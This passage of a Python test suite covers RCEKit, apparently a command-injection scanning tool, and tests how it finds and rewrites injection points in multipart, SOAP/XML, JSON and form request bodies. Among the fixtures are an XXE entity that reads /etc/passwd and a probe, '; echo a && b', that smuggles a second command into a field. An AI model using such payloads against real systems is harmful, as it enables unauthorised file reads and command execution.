        encoded = self._encode(forged)
        self.assertNotIn("\r", encoded)
        self.assertNotIn("\n", encoded)
        self.assertEqual(self._encode("a\r\nb"), "a  b")

    def test_an_encoded_filename_round_trips_through_the_readers(self):
        # Whatever the escaping produces has to be a filename RCEKit's own
        # parsers still read back, or a finding would name a value nobody sent.
        head = ('Content-Disposition: form-data; name="f"; filename="'
                + self._encode('a"b') + '"')
        self.assertEqual(rcekit._multipart_field_name(head), "f")
        self.assertEqual(rcekit._multipart_filename(head), 'a\\"b')


class MultipartDispositionOrderTestCase(unittest.TestCase):
    """`filename` ends in `name`, and the field-name pattern had no boundary.

    Pre-existing, and found while building the filename kind rather than
    reported: `form-data; filename="second.png"; name="report"` enumerated as a
    field called `second.png`, because an unanchored `name="..."` matches inside
    `filename="..."`. Parameter order is free in RFC 7578 and libraries differ.

    It is fixed here rather than separately because the filename kind uses the
    field name as its identity and as the key its placement re-checks, so the
    new kind is wrong without it. The near neighbours are the two orderings and
    the part that has only a name."""

    def _field(self, disposition):
        return rcekit._multipart_field_name("Content-Disposition: " + disposition)

    def test_the_field_name_is_read_in_either_parameter_order(self):
        self.assertEqual(self._field('form-data; name="avatar"; filename="a.txt"'), "avatar")
        self.assertEqual(self._field('form-data; filename="a.txt"; name="avatar"'), "avatar")

    def test_a_filename_is_not_mistaken_for_the_field_name(self):
        # The exact failure: before the boundary, this returned "second.png".
        self.assertEqual(self._field('form-data; filename="second.png"; name="report"'),
                         "report")

    def test_a_part_with_only_a_filename_has_no_field_name(self):
        self.assertIsNone(self._field('form-data; filename="orphan.txt"'))

    def test_a_disposition_with_no_space_before_the_parameter_still_reads(self):
        self.assertEqual(rcekit._multipart_field_name('Content-Disposition:name="x"'), "x")

    def test_an_unquoted_parameter_is_not_read(self):
        # Quoted form only, as before: RFC 7578 requires the quotes and every
        # library that writes a multipart body emits them.
        self.assertIsNone(self._field("form-data; name=plain"))
        self.assertIsNone(rcekit._multipart_filename("Content-Disposition: form-data; "
                                                     "name=\"f\"; filename=plain.txt"))


SOAP_BODY = (
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">\n'
    "  <soap:Body>\n"
    '    <getUser id="42" realm=\'corp\'>\n'
    "      <name>alice</name>\n"
    "      <note><![CDATA[free text]]></note>\n"
    "    </getUser>\n"
    "    <items>\n"
    '      <item sku="a1">one</item>\n'
    '      <item sku="b2">two</item>\n'
    "    </items>\n"
    "  </soap:Body>\n"
    "</soap:Envelope>"
)

RAW_SOAP = (
    "POST /services/user HTTP/1.1\r\n"
    "Host: target.example\r\n"
    "Content-Type: text/xml; charset=utf-8\r\n"
    "SOAPAction: getUser\r\n"
    "\r\n"
    + SOAP_BODY
)


class XmlInjectionPointTestCase(unittest.TestCase):
    """An XML body had one injection point, and it was not a real one.

    No branch recognised XML, so an envelope fell through to the form branch --
    which it reaches because a prolog and every attribute contain `=`. Splitting
    it on `&` produced exactly one point named `<?xml version`, and every probe
    for it rewrote the prolog. The run printed a point and a probe count while
    no element or attribute in the document was ever tested, which is the
    failure that matters: coverage reported and not delivered reads exactly like
    a clean target.
    """

    def setUp(self):
        self.req = parse_raw_request(RAW_SOAP)
        self.body = self.req["body"]

    def _points(self, **kwargs):
        return rcekit.enumerate_injection_points(self.req, **kwargs)

    def _xml(self, **kwargs):
        return [p for p in self._points(**kwargs) if p.kind == "xml"]

    def _place(self, name, mark="FUZZ"):
        point = next(p for p in self._xml() if p.name == name)
        return rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.body, point, mark)

    def test_elements_attributes_and_cdata_are_all_candidates(self):
        found = {p.name for p in self._xml()}
        self.assertIn("soap:Envelope/soap:Body/getUser/name", found)
        self.assertIn("soap:Envelope/soap:Body/getUser/@id", found)
        self.assertIn("soap:Envelope/soap:Body/getUser/@realm", found)
        self.assertIn("soap:Envelope/soap:Body/getUser/note/cdata()", found)

    def test_the_bogus_form_point_is_gone(self):
        # The regression this branch exists for. An envelope must not be read
        # as `a=1&b=2`, and the one point that produced is named here so a
        # future refactor that restores the fall-through fails loudly.
        points = self._points()
        self.assertFalse([p for p in points if p.kind == "form"])
        self.assertFalse([p for p in points if p.name.startswith("<?xml")])

    def test_a_repeated_sibling_is_indexed_from_the_second(self):
        # Both `item` elements are reachable. Addressing by name alone would
        # rewrite the first for either candidate, so the second would be
        # counted as covered and tested nowhere.
        names = [p.name for p in self._xml() if "/items/" in p.name and "@" not in p.name]
        self.assertEqual(names, ["soap:Envelope/soap:Body/items/item",
                                 "soap:Envelope/soap:Body/items/item[2]"])
        self.assertIn("<item sku=\"a1\">FUZZ</item>",
                      self._place("soap:Envelope/soap:Body/items/item")[2])
        self.assertIn("<item sku=\"b2\">FUZZ</item>",
                      self._place("soap:Envelope/soap:Body/items/item[2]")[2])

    def test_namespace_declarations_are_not_candidates(self):
        # A payload in a namespace URI renames the element instead of reaching
        # anything that reads a value.
        self.assertFalse([p for p in self._xml() if p.name.endswith("@xmlns:soap")])

    def test_placement_changes_the_value_and_nothing_else(self):
        _target, _headers, body = self._place("soap:Envelope/soap:Body/getUser/name")
        self.assertIn("<name>FUZZ</name>", body)
        # Byte for byte outside the span: a signed or whitespace-significant
        # envelope has to survive, which is why the document is spliced rather
        # than parsed and re-emitted.
        self.assertEqual(body.replace("FUZZ", "alice"), self.body)

    def test_an_attribute_keeps_the_quoting_style_it_was_captured_with(self):
        self.assertIn("realm='FUZZ'", self._place("soap:Envelope/soap:Body/getUser/@realm")[2])
        self.assertIn('id="FUZZ"', self._place("soap:Envelope/soap:Body/getUser/@id")[2])

    def test_a_point_that_no_longer_describes_the_body_places_nothing(self):
        # Offsets from another capture would otherwise overwrite whatever
        # happens to sit at them here.
        point = rcekit.InjectionPoint("xml", "soap:Envelope/soap:Body/getUser/name",
                                      "x", (3, 9))
        self.assertIsNone(rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.body, point, "FUZZ"))

    def test_a_signed_envelope_yields_no_xml_point(self):
        # Rewriting any byte breaks the digest, so every probe would come back
        # refused for a reason that has nothing to do with the sink.
        signed = SOAP_BODY.replace(
            "<soap:Body>",
            '<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
            "<ds:SignatureValue>AA==</ds:SignatureValue></ds:Signature><soap:Body>")
        head = RAW_SOAP.split("\r\n\r\n")[0]
        req = parse_raw_request(head + "\r\n\r\n" + signed)
        self.assertTrue(rcekit.xml_body_is_signed(signed))
        self.assertFalse([p for p in rcekit.enumerate_injection_points(req) if p.kind == "xml"])

    def test_the_kind_can_be_narrowed_away_without_the_form_branch_claiming_it(self):
        # Applying the filter inside the branch rather than on it: asking for
        # form points against an envelope finds none, instead of finding the
        # one that tests nothing.
        self.assertFalse([p for p in self._points(kinds=("form",)) if p.kind in ("xml", "form")])
        self.assertTrue(self._xml(kinds=("xml",)))

    def test_a_doctype_with_an_internal_subset_does_not_swallow_the_document(self):
        # The capture an XXE test is built from. Every entity declaration ends
        # in `>`, so the first `>` is not the end of the DOCTYPE.
        body = ('<?xml version="1.0"?>'
                '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>'
                "<root><a>hi</a></root>")
        self.assertEqual([(k, p) for k, p, _s, _e in rcekit._xml_value_spans(body)],
                         [("text", "root/a")])

    def test_a_plain_doctype_before_a_cdata_section_does_not_swallow_it(self):
        # `]]>` contains `]>`, so looking for the subset's close anywhere after
        # the DOCTYPE finds the CDATA's and skips the body with it.
        body = ('<?xml version="1.0"?><!DOCTYPE foo SYSTEM "f.dtd">'
                "<root><a><![CDATA[x]]></a><b>bee</b></root>")
        self.assertEqual([p for _k, p, _s, _e in rcekit._xml_value_spans(body)],
                         ["root/a/cdata()", "root/b"])

    def test_the_scanner_never_raises_on_a_capture_it_cannot_read(self):
        # The input is whatever the operator captured, and a document that
        # does not close a tag is still the one carrying the sink.
        for broken in ("<a><b>x", "<<<>>>", "<!--", "<![CDATA[x", "<?xml", "", "<a/>",
                       "<a attr=unquoted>x</a>", "</a>", "<a>" * 500):
            self.assertIsInstance(rcekit._xml_value_spans(broken), list, broken)

    def test_the_span_count_is_bounded(self):
        body = "<root>" + "".join(f"<n>{i}</n>" for i in range(400)) + "</root>"
        self.assertEqual(len(rcekit._xml_value_spans(body)), rcekit._XML_SPAN_LIMIT)


class XmlSignatureDetectionTestCase(unittest.TestCase):
    """A signature is an element *in* a namespace, and neither half decides it.

    Reading the namespace URI alone suppressed every point in a document that
    merely predeclared the prefix -- which plenty of WS-* schemas do on the
    envelope root whether or not anything is signed -- so a testable request
    reported that there was nothing to test. Reading the element name alone is
    the other half of the same mistake: `<Signature>` is an ordinary element in
    plenty of schemas. The cases below are deliberately near neighbours of each
    other, because a guard like this does not break on an obvious stranger."""

    def _points(self, body):
        req = parse_raw_request("POST /s HTTP/1.1\r\nHost: t.example\r\n"
                                "Content-Type: text/xml\r\n\r\n" + body)
        return [p.name for p in rcekit.enumerate_injection_points(req) if p.kind == "xml"]

    def test_a_declared_but_unused_prefix_is_not_a_signature(self):
        # The finding. A schema that predeclares the prefix on the root is not
        # a signed document, and suppressing its points reports a testable
        # request as having nothing to test.
        body = ('<root xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
                "<cmd>x</cmd></root>")
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertEqual(self._points(body), ["root/cmd"])

    def test_the_namespace_uri_in_text_content_is_not_a_signature(self):
        body = ("<root><note>see http://www.w3.org/2000/09/xmldsig# for details</note>"
                "<cmd>x</cmd></root>")
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertIn("root/cmd", self._points(body))

    def test_an_element_named_signature_outside_the_namespace_is_not_one(self):
        # The other half. Deciding on the name would call this signed.
        body = "<root><Signature>abc</Signature><cmd>x</cmd></root>"
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertIn("root/cmd", self._points(body))

    def test_a_signature_element_bound_to_another_namespace_is_not_one(self):
        body = '<root xmlns:s="urn:other"><s:Signature>a</s:Signature><cmd>x</cmd></root>'
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertIn("root/cmd", self._points(body))

    def test_a_prefixed_signature_in_the_dsig_namespace_is_one(self):
        body = ('<root xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'
                "<ds:Signature>a</ds:Signature><cmd>x</cmd></root>")
        self.assertTrue(rcekit.xml_body_is_signed(body))
        self.assertEqual(self._points(body), [])

    def test_a_default_namespaced_signature_is_one(self):
        # The declaration sits on the Signature element itself, which is how
        # a detached signature is usually written.
        body = ('<root><Signature xmlns="http://www.w3.org/2000/09/xmldsig#">a</Signature>'
                "<cmd>x</cmd></root>")
        self.assertTrue(rcekit.xml_body_is_signed(body))
        self.assertEqual(self._points(body), [])

    def test_a_prefix_bound_on_the_signature_element_itself_is_one(self):
        body = ('<Envelope><ds:Signature '
                'xmlns:ds="http://www.w3.org/2000/09/xmldsig#"/><cmd>x</cmd></Envelope>')
        self.assertTrue(rcekit.xml_body_is_signed(body))
        self.assertEqual(self._points(body), [])

    def test_a_body_without_the_namespace_at_all_short_circuits(self):
        self.assertFalse(rcekit.xml_body_is_signed("<root><cmd>x</cmd></root>"))
        self.assertFalse(rcekit.xml_body_is_signed(""))
        self.assertFalse(rcekit.xml_body_is_signed(None))

    def test_a_commented_out_signature_example_is_not_a_signature(self):
        # The regex scan reads the whole document, so an example in a comment
        # counted as markup -- the same wrong answer, in the same direction, as
        # the URI-substring test this check replaced.
        body = (f'<Envelope xmlns:ds="{rcekit._XML_DSIG_NS}">'
                "<!-- a signed request puts <ds:Signature> here -->"
                "<Body><cmd>x</cmd></Body></Envelope>")
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertEqual(self._points(body), ["Envelope/Body/cmd"])

    def test_a_signature_inside_cdata_is_not_a_signature(self):
        body = (f'<Envelope xmlns:ds="{rcekit._XML_DSIG_NS}">'
                "<doc><![CDATA[<ds:Signature>example</ds:Signature>]]></doc>"
                "<Body><cmd>x</cmd></Body></Envelope>")
        self.assertFalse(rcekit.xml_body_is_signed(body))
        self.assertIn("Envelope/Body/cmd", self._points(body))

    def test_a_declaration_only_inside_a_comment_binds_no_prefix(self):
        body = (f'<Envelope><!-- xmlns:ds="{rcekit._XML_DSIG_NS}" -->'
                "<ds:Signature/><Body><cmd>x</cmd></Body></Envelope>")
        self.assertFalse(rcekit.xml_body_is_signed(body))

    def test_a_real_signature_after_an_inert_region_is_still_found(self):
        # The near neighbours of the three above: blanking the inert regions
        # must not blank the markup around them.
        for inert in ("<!-- note -->", "<d><![CDATA[a]]></d>",
                      "<d><![CDATA[contains ]]> a delimiter]]></d>"):
            body = (f'<Envelope xmlns:ds="{rcekit._XML_DSIG_NS}">{inert}'
                    "<ds:Signature>a</ds:Signature><Body><cmd>x</cmd></Body></Envelope>")
            self.assertTrue(rcekit.xml_body_is_signed(body), inert)
            self.assertEqual(self._points(body), [], inert)

    def test_blanking_inert_regions_preserves_the_document_length(self):
        body = "<a><!-- hidden --><b><![CDATA[more]]></b></a>"
        self.assertEqual(len(rcekit._xml_without_inert(body)), len(body))
        self.assertNotIn("hidden", rcekit._xml_without_inert(body))
        self.assertNotIn("more", rcekit._xml_without_inert(body))
        self.assertIn("<b>", rcekit._xml_without_inert(body))

    def test_an_unterminated_inert_region_blanks_to_the_end(self):
        # Never raises, for the same reason the span scanner does not.
        self.assertEqual(len(rcekit._xml_without_inert("<a><!-- open")), len("<a><!-- open"))
        self.assertEqual(len(rcekit._xml_without_inert("<a><![CDATA[open")),
                         len("<a><![CDATA[open"))


class XmlPointCarriesItsOwnEncodingTestCase(unittest.TestCase):
    """The marker cannot be located to work out the escaping.

    The delivery layer replaces *every* occurrence of `FUZZ`, so a capture that
    already contains a literal `FUZZ` of its own has two, and the first one is
    not the point under test. Reading the first picked that other span's shape:
    a probe aimed at element text was escaped as CDATA, so its `&` went on the
    wire bare and the target refused to parse the document -- a whole sink
    answering `negative` for a reason that has nothing to do with the sink.

    XML is the only kind this can happen to, because it is the only one whose
    encoding depends on *where* in the body the value sits rather than on what
    the body is. So the point carries its own shape and the engine is told,
    instead of searching for it."""

    CAPTURE = ("POST /s HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: text/xml\r\n\r\n"
               "<root><doc><![CDATA[FUZZ]]></doc><cmd>alice</cmd></root>")

    def setUp(self):
        self.kit = RCEKit()
        self.points = [p for p in
                       rcekit.enumerate_injection_points(parse_raw_request(self.CAPTURE))
                       if p.kind == "xml"]

    def test_each_xml_point_declares_its_own_shape(self):
        self.assertEqual({p.name: p.span for p in self.points},
                         {"root/doc/cdata()": "cdata", "root/cmd": "text"})

    def test_a_non_xml_point_declares_no_shape(self):
        # Its escaping is a property of the body, not of the position.
        req = parse_raw_request("POST /s HTTP/1.1\r\nHost: t.example\r\n"
                                "Content-Type: application/json\r\n\r\n"
                                '{"cmd": "alice"}')
        point = next(p for p in rcekit.enumerate_injection_points(req) if p.kind == "json")
        self.assertEqual(point.span, "")

    def test_the_point_supplied_encoder_keeps_the_document_well_formed(self):
        target = next(p for p in self.points if p.name == "root/cmd")
        url, _m, data, hdrs, _l = rcekit.build_request_inputs(self.CAPTURE, point=target)
        _t, rendered, _h = self.kit._build_verify_request(
            "; echo a && b", url, data, hdrs, "query_value", f"xml_{target.span}")
        body = rendered.decode()
        self.assertIn("<cmd>; echo a &amp;&amp; b</cmd>", body)
        self.assertNotIn("&& b</cmd>", body, "a bare & in element text is not well-formed")

    def test_locating_the_marker_declines_when_two_shapes_claim_it(self):
        # Rather than guessing one and mis-escaping silently. `raw` is what an
        # XML body got before any of this existed, and --verify-body-location
        # settles it.
        _u, _m, data, hdrs, _l = rcekit.build_request_inputs(
            self.CAPTURE, point=next(p for p in self.points if p.name == "root/cmd"))
        self.assertEqual(data.count("FUZZ"), 2, "the capture's own marker is still there")
        self.assertEqual(self.kit._detect_body_location(data, hdrs), "raw")

    def test_an_unambiguous_inline_marker_is_still_located(self):
        for body, want in [('<a id="FUZZ"><b>x</b></a>', "xml_attr"),
                           ("<a><b>FUZZ</b></a>", "xml_text"),
                           ("<a><b><![CDATA[FUZZ]]></b></a>", "xml_cdata"),
                           # Two markers of the same shape are not ambiguous:
                           # both want the same escaping.
                           ("<a><b>FUZZ</b><c>FUZZ</c></a>", "xml_text")]:
            self.assertEqual(
                self.kit._detect_body_location(body, ["Content-Type: text/xml"]), want, body)

    def test_all_occurrences_finds_every_marker_not_just_the_first(self):
        self.assertEqual(rcekit._all_occurrences("aXbXc", "X"), [1, 3])
        self.assertEqual(rcekit._all_occurrences("XX", "X"), [0, 1])
        self.assertEqual(rcekit._all_occurrences("abc", "X"), [])
        self.assertEqual(rcekit._all_occurrences("abc", ""), [])


class XmlEmptyLeafValueTestCase(unittest.TestCase):
    """An empty field is still a field.

    `<cmd></cmd>` and `<cmd>   </cmd>` are the ordinary shape of a value in a
    SOAP template, and a JSON `""` leaf and a form `key=` are both candidates
    already -- XML was the only carrier that dropped them, so an envelope of
    placeholders could report no body injection points at all.

    The rule is not "is this text blank", because that answers the same for a
    placeholder field and for the indentation of a pretty-printed envelope. It
    is "did this element have an element child", and the pretty-printed parent
    below is the near neighbour that tells the two apart."""

    def _spans(self, body):
        return [(kind, path) for kind, path, _s, _e in rcekit._xml_value_spans(body)]

    def test_an_empty_leaf_is_a_candidate(self):
        self.assertEqual(self._spans("<root><cmd></cmd></root>"), [("text", "root/cmd")])

    def test_a_whitespace_only_leaf_is_a_candidate(self):
        self.assertEqual(self._spans("<root><cmd>   </cmd></root>"), [("text", "root/cmd")])

    def test_a_pretty_printed_parent_is_not_a_candidate(self):
        # Its whitespace is indentation. This is the case the blank test could
        # not tell from the two above.
        body = "<Body>\n  <getUser>\n    <n>a</n>\n  </getUser>\n</Body>"
        self.assertEqual(self._spans(body), [("text", "Body/getUser/n")])

    def test_a_leaf_with_a_value_yields_exactly_one_span(self):
        # The closing tag must not add a second, empty one beside the value.
        self.assertEqual(self._spans("<root><cmd>x</cmd></root>"), [("text", "root/cmd")])

    def test_a_cdata_leaf_yields_only_its_cdata_span(self):
        self.assertEqual(self._spans("<note><![CDATA[free text]]></note>"),
                         [("cdata", "note/cdata()")])
        self.assertEqual(self._spans("<note><![CDATA[]]></note>"),
                         [("cdata", "note/cdata()")])

    def test_mixed_content_keeps_both_of_its_text_runs(self):
        self.assertEqual(self._spans("<a>x<b/>y</a>"), [("text", "a"), ("text", "a")])

    def test_a_self_closing_element_is_not_a_candidate(self):
        # It has no text node, so rewriting it would test a shape the
        # application never sends -- the reason _set_json_tokens refuses to
        # create a key that was not there.
        self.assertEqual(self._spans("<root><cmd/></root>"), [])

    def test_an_empty_span_places_the_payload_between_the_tags(self):
        body = "<root><cmd></cmd></root>"
        req = parse_raw_request("POST /s HTTP/1.1\r\nHost: t.example\r\n"
                                "Content-Type: text/xml\r\n\r\n" + body)
        point = next(p for p in rcekit.enumerate_injection_points(req) if p.kind == "xml")
        self.assertEqual(point.tokens[0], point.tokens[1], "the span is zero-length")
        _t, _h, placed = rcekit.place_injection_point(
            req["target"], req["headers"], body, point, "FUZZ")
        self.assertEqual(placed, "<root><cmd>FUZZ</cmd></root>")

    def test_the_shipped_envelope_gains_no_spurious_span(self):
        # The regression guard for the restructuring: the SOAP fixture's spans
        # are what they were before the closing tag learned to emit.
        self.assertEqual(
            self._spans(SOAP_BODY),
            [("attr", "soap:Envelope/soap:Body/getUser/@id"),
             ("attr", "soap:Envelope/soap:Body/getUser/@realm"),
             ("text", "soap:Envelope/soap:Body/getUser/name"),
             ("cdata", "soap:Envelope/soap:Body/getUser/note/cdata()"),
             ("attr", "soap:Envelope/soap:Body/items/item/@sku"),
             ("text", "soap:Envelope/soap:Body/items/item"),
             ("attr", "soap:Envelope/soap:Body/items/item[2]/@sku"),
             ("text", "soap:Envelope/soap:Body/items/item[2]")])


class JsonByteOrderMarkTestCase(unittest.TestCase):
    """A marked JSON capture yielded no body point at all.

    The same U+FEFF that sent an XML body down the form branch sent a JSON body
    nowhere: `str.strip()` leaves the mark, so the test on the first character
    said "not JSON", and `-p NAME` could not reach a JSON field either. Fixing
    that test alone would not have been enough — `json.loads` rejects the mark
    outright ("Unexpected UTF-8 BOM"), so the branch and the parse had to agree.

    The cases below assert the four observable outcomes together rather than one
    each, because the failure this bug had was precisely that one site tolerated
    the mark and the next rejected it."""

    BOM = "\ufeff"

    def setUp(self):
        self.body = self.BOM + '{"note": "x", "cmd": "alice"}'
        self.raw = ("POST /api HTTP/1.1\r\nHost: t.example\r\n"
                    "Content-Type: application/json\r\n\r\n" + self.body)
        self.req = parse_raw_request(self.raw)
        self.kit = RCEKit()

    def test_the_mark_defeats_strip_and_json_loads_alike(self):
        # Why the fix is two things and not one.
        self.assertEqual(self.BOM.strip(), self.BOM)
        with self.assertRaises(ValueError):
            json.loads(self.BOM + "{}")
        self.assertEqual(rcekit.strip_bom(self.BOM + "{}"), "{}")
        self.assertEqual(rcekit.strip_bom("{}"), "{}")
        self.assertEqual(rcekit.strip_bom(None), "")

    def test_every_path_agrees_that_a_marked_body_is_json(self):
        points = rcekit.enumerate_injection_points(self.req)
        self.assertEqual([p.name for p in points if p.kind == "json"], ["note", "cmd"])
        self.assertFalse([p for p in points if p.kind == "form"],
                         "a marked JSON body must not fall through to the form branch")
        target = next(p for p in points if p.kind == "json" and p.name == "cmd")
        _u, _m, data, hdrs, label = rcekit.build_request_inputs(self.raw, point=target)
        self.assertEqual(label, "JSON field 'cmd'")
        self.assertEqual(self.kit._detect_body_location(data, hdrs), "json_string")
        # -p NAME goes through its own branch and its own parse.
        _u, _m, by_name, _h, injection = rcekit.build_request_inputs(self.raw, param="cmd")
        self.assertEqual(injection, "JSON field 'cmd'")
        self.assertIn('"cmd": "FUZZ"', by_name)

    def test_the_mark_is_sent_back_as_captured(self):
        # This path re-serialises, so the mark would otherwise be dropped. The
        # capture carried it and the application accepted it.
        target = next(p for p in rcekit.enumerate_injection_points(self.req)
                      if p.kind == "json" and p.name == "cmd")
        _t, _h, placed = rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.body, target, "FUZZ")
        self.assertTrue(placed.startswith(self.BOM), repr(placed))
        self.assertIn('"cmd": "FUZZ"', placed)
        self.assertIn('"note": "x"', placed)

    def test_an_unmarked_capture_gains_no_mark(self):
        # The near neighbour, and the one every other test in this file uses.
        plain = '{"note": "x", "cmd": "alice"}'
        raw = ("POST /api HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/json\r\n\r\n" + plain)
        _u, _m, data, _h, _l = rcekit.build_request_inputs(raw, param="cmd")
        self.assertEqual(data, '{"note": "x", "cmd": "FUZZ"}')
        self.assertFalse(data.startswith(self.BOM))
        self.assertEqual(rcekit._restore_bom(plain, "{}"), "{}")
        self.assertEqual(rcekit._restore_bom(self.BOM + plain, "{}"), self.BOM + "{}")

    def test_a_marked_xml_capture_still_works_through_the_shared_helper(self):
        # Both carriers now ask the same helper, so a regression in it would
        # take out the XML branch the same way.
        raw = ("POST /s HTTP/1.1\r\nHost: t.example\r\nContent-Type: text/xml\r\n\r\n"
               + self.BOM + '<?xml version="1.0"?><root><cmd>x</cmd></root>')
        points = rcekit.enumerate_injection_points(parse_raw_request(raw))
        self.assertEqual([p.name for p in points if p.kind == "xml"], ["root/cmd"])
        self.assertFalse([p for p in points if p.kind == "form"])

    def test_a_marked_body_that_is_neither_is_untouched(self):
        # A mark is not a licence to guess: a body that is not JSON or XML with
        # it stripped still goes through the paths it did before.
        self.assertEqual(
            self.kit._detect_body_location(self.BOM + "a=1&b=2", []), "form_value")
        self.assertEqual(self.kit._detect_body_location(self.BOM + "opaque", []), "raw")

    def test_whitespace_after_the_mark_does_not_hide_the_body(self):
        """The order of the two strips is the whole of this case.

        `str.strip()` stops at a mark, because U+FEFF is not whitespace, so
        stripping first leaves a newline still in front of the delimiter and
        every test on the first character says "not JSON" about a document
        `json.loads` accepts. That is the same branch-disagrees-with-parse
        failure the mark handling exists to end, reached by writing the rule
        correctly and the order backwards."""
        self.assertEqual(rcekit.strip_bom_then_space(self.BOM + "\n{}"), "{}")
        self.assertEqual(rcekit.strip_bom_then_space("  \n{}  "), "{}")
        self.assertEqual(rcekit.strip_bom_then_space(None), "")
        # The order, stated as the thing that goes wrong without it.
        wrong_order = rcekit.strip_bom((self.BOM + "\n{}").strip())
        self.assertEqual(wrong_order, "\n{}",
                         "stripping whitespace first cannot reach past the mark")
        self.assertNotIn(wrong_order[:1], "{[",
                         "which is why every shape test said 'not JSON'")
        self.assertEqual(rcekit.strip_bom_then_space(self.BOM + "\n{}")[:1], "{")

        for ctype, body, kind, want in [
            ("application/json", '{"cmd": "x", "note": "y"}', "json", ["cmd", "note"]),
            ("text/xml", "<root><cmd>x</cmd></root>", "xml", ["root/cmd"]),
        ]:
            raw = (f"POST /api HTTP/1.1\r\nHost: t.example\r\n"
                   f"Content-Type: {ctype}\r\n\r\n" + self.BOM + "\n" + body)
            points = rcekit.enumerate_injection_points(parse_raw_request(raw))
            self.assertEqual([p.name for p in points if p.kind == kind], want, ctype)
            self.assertFalse([p for p in points if p.kind == "form"], ctype)

    def test_whitespace_after_the_mark_does_not_hide_a_named_parameter(self):
        raw = ("POST /api HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/json\r\n\r\n"
               + self.BOM + '\n{"cmd": "x"}')
        _u, _m, data, _h, injection = rcekit.build_request_inputs(raw, param="cmd")
        self.assertEqual(injection, "JSON field 'cmd'")
        self.assertIn('"cmd": "FUZZ"', data)

    def test_a_form_key_behind_the_mark_is_addressable_and_readable(self):
        """A mark sits in front of the *first* key, where it is an artefact of
        how the body was encoded rather than part of the field name.

        The point is therefore named without it -- so a report does not print an
        invisible character and `-p NAME` addresses what the operator can read --
        while the body keeps its own bytes, because a urlencoded parser on the
        far side sees the mark too and a key RCEKit rewrote is a key it
        changed."""
        raw = ("POST /api HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/x-www-form-urlencoded\r\n\r\n"
               + self.BOM + "cmd=alice&note=x")
        points = rcekit.enumerate_injection_points(parse_raw_request(raw))
        self.assertEqual([p.name for p in points if p.kind == "form"], ["cmd", "note"])
        _u, _m, data, _h, injection = rcekit.build_request_inputs(raw, param="cmd")
        self.assertEqual(injection, "body param 'cmd'")
        # The key goes on the wire as captured, mark and all.
        self.assertEqual(data, self.BOM + "cmd=FUZZ&note=x")

    def test_an_unmarked_form_key_is_matched_exactly_as_before(self):
        # The near neighbour: tolerating a mark on the comparison must not make
        # the match loose for anything else.
        self.assertEqual(rcekit._mark_urlencoded_param("cmd=a&note=b", "cmd", "F"),
                         "cmd=F&note=b")
        self.assertIsNone(rcekit._mark_urlencoded_param("cmd=a", "cm", "F"))
        self.assertIsNone(rcekit._mark_urlencoded_param("cmd=a", "cmdx", "F"))
        self.assertEqual(
            rcekit._mark_urlencoded_param(self.BOM + "cmd=a", self.BOM + "cmd", "F"),
            self.BOM + "cmd=F", "the captured spelling must still match itself")


class XmlByteOrderMarkTestCase(unittest.TestCase):
    """A byte-order mark is not whitespace, and `str.strip()` leaves it in.

    The cost is not a missed point but the wrong branch: a body with a prolog
    contains `=`, so a capture whose XML begins with U+FEFF fell through to the
    form branch and produced the single bogus point named after the prolog --
    the exact point the xml kind exists to replace. .NET clients emit a mark
    routinely."""

    BOM = "\ufeff"

    def test_the_mark_survives_strip_which_is_why_this_case_exists(self):
        self.assertEqual(self.BOM.strip(), self.BOM)
        self.assertFalse(self.BOM.isspace())

    def test_a_marked_envelope_is_enumerated_as_xml(self):
        body = self.BOM + '<?xml version="1.0"?><root><cmd>x</cmd></root>'
        req = parse_raw_request("POST /s HTTP/1.1\r\nHost: t.example\r\n"
                                "Content-Type: text/xml\r\n\r\n" + body)
        points = rcekit.enumerate_injection_points(req)
        self.assertEqual([p.name for p in points if p.kind == "xml"], ["root/cmd"])
        self.assertFalse([p for p in points if p.kind == "form"],
                         "the prolog must not come back as a form point")

    def test_a_marked_body_picks_an_xml_encoding_with_or_without_the_type(self):
        kit = RCEKit()
        marked = self.BOM + "<root><cmd>FUZZ</cmd></root>"
        self.assertEqual(kit._detect_body_location(marked, ["Content-Type: text/xml"]),
                         "xml_text")
        # Without an XML content type the first character was the only signal,
        # so this is the half that was wrong on its own.
        self.assertEqual(
            kit._detect_body_location(marked, ["Content-Type: application/octet-stream"]),
            "xml_text")

    def test_an_unmarked_body_is_unaffected(self):
        kit = RCEKit()
        self.assertEqual(
            kit._detect_body_location("<root><cmd>FUZZ</cmd></root>",
                                      ["Content-Type: text/xml"]), "xml_text")
        self.assertTrue(rcekit.starts_xml_body("<a/>"))
        self.assertFalse(rcekit.starts_xml_body("a=1"))
        self.assertFalse(rcekit.starts_xml_body(""))


class BodyLocationChoicesTestCase(unittest.TestCase):
    """The CLI's choices and the encoder registry cannot be two lists.

    `multipart_filename` was added to `_INJECTION_ENCODERS`, documented as a
    `--verify-body-location` value in the reference, the guide and the
    changelog, and left out of the parser's hand-maintained copy -- so the CLI
    answered `invalid choice` to its own documentation, and the encoder was
    reachable only through an enumerated point.

    The choices are derived now, and these pin the derivation: an encoder added
    later is offered without anyone remembering to, and one that encodes
    somewhere other than the body is still refused."""

    def _parse(self, *args):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)

    def _accepts(self, value):
        """Whether the parser accepts the value, judged by the exit status.

        Not by reading argparse's `choose from ...` wording, which an earlier
        version of this test did. That string is a human-readable message and
        not an interface: the parse came back empty on the CI runner while
        passing on every interpreter here, including the same 3.12, and when it
